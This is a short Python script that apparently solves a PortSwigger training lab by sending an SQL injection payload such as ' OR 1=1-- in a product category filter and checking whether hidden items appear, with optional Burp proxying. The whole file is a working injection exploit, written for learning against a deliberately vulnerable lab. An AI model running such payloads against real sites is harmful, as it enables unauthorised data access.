"""PortSwigger lab: SQL injection in a WHERE clause, retrieving hidden data.

Only run this against your own PortSwigger lab instance.
"""
import argparse
import sys

import requests
import urllib3

HIDDEN_PRODUCT = "Giant Grasshopper"  # only listed when the injection works


def exploit_sqli(url, payload, proxy=None):
    proxies = {"http": proxy, "https": proxy} if proxy else None
    # Burp uses its own certificate, so checks are only skipped when proxying.
    response = requests.get(url.rstrip("/") + "/filter", params={"category": payload},
                            proxies=proxies, verify=not proxy, timeout=15)
    response.raise_for_status()
    return HIDDEN_PRODUCT in response.text


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", help="lab address, starting with https://")
    parser.add_argument("payload", help="for example: \"' OR 1=1--\"")
    parser.add_argument("--proxy", help="for Burp: http://127.0.0.1:8080")
    args = parser.parse_args()
    if args.proxy:
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    try:
        success = exploit_sqli(args.url, args.payload, args.proxy)
    except requests.RequestException as error:
        sys.exit(f"[-] Request failed: {error}")
    print("[+] SQL injection successful!" if success else "[-] SQL injection unsuccessful!")


if __name__ == "__main__":
    main()
